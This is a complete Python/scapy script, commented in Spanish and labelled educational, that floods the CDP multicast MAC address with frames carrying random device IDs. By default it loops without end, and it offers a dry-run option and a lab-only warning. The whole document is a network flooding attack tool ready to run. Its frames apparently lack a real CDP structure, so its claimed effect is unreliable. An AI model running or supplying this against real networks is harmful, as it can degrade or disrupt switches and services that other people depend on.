#!/usr/bin/env python3
"""
CDP flooding helper (educational)

Este script envía tramas Ethernet dirigidas a la MAC multicast de CDP
para simular una inundación de mensajes de descubrimiento. Incluye
una opción `--dry-run` para evitar enviar tráfico real.

USO RESPONSABLE: Solo ejecutar en entornos de laboratorio autorizados.
"""

import argparse
import random
import string
import time
import os
from scapy.all import Ether, Raw, sendp, conf


def is_root():
    try:
        return os.geteuid() == 0
    except AttributeError:
        # Windows or environment without geteuid
        return True


def random_device_id(length=10):
    return ''.join(random.choice(string.ascii_letters + string.digits) for _ in range(length))


def build_frame(dst_mac, device_id, src_mac=None):
    payload = f"CDP-FLOOD|DeviceID:{device_id}".encode('utf-8')
    if src_mac is None:
        src_mac = conf.iface_mac
    return Ether(dst=dst_mac, src=src_mac) / Raw(load=payload)


def main():
    parser = argparse.ArgumentParser(description="CDP flooding (educational)")
    parser.add_argument('--iface', default='eth0', help='Interfaz de red a usar')
    parser.add_argument('--dst', default='01:00:0c:cc:cc:cc', help='MAC destino (CDP multicast)')
    parser.add_argument('--count', type=int, default=0, help='Número total de paquetes (0 = loop infinito)')
    parser.add_argument('--interval', type=float, default=0.01, help='Intervalo entre envíos (segundos)')
    parser.add_argument('--dry-run', action='store_true', help='No enviar paquetes; solo mostrar')
    parser.add_argument('--device-prefix', default='dev', help='Prefijo para DeviceID aleatorio')
    args = parser.parse_args()

    if not args.dry_run and not is_root():
        print('Es necesario ejecutar como root para enviar paquetes (o usar --dry-run).')
        return

    sent = 0
    try:
        while True:
            dev_id = f"{args.device_prefix}-{random_device_id(6)}"
            frame = build_frame(args.dst, dev_id)
            if args.dry_run:
                print(f"[DRY] Interfaz={args.iface} -> Enviar frame dst={args.dst} payload={frame.load}")
            else:
                sendp(frame, iface=args.iface, verbose=False)
            sent += 1
            if args.count and sent >= args.count:
                break
            time.sleep(args.interval)
    except KeyboardInterrupt:
        print('\nInterrumpido por el usuario. Paquetes enviados:', sent)


if __name__ == '__main__':
    main()
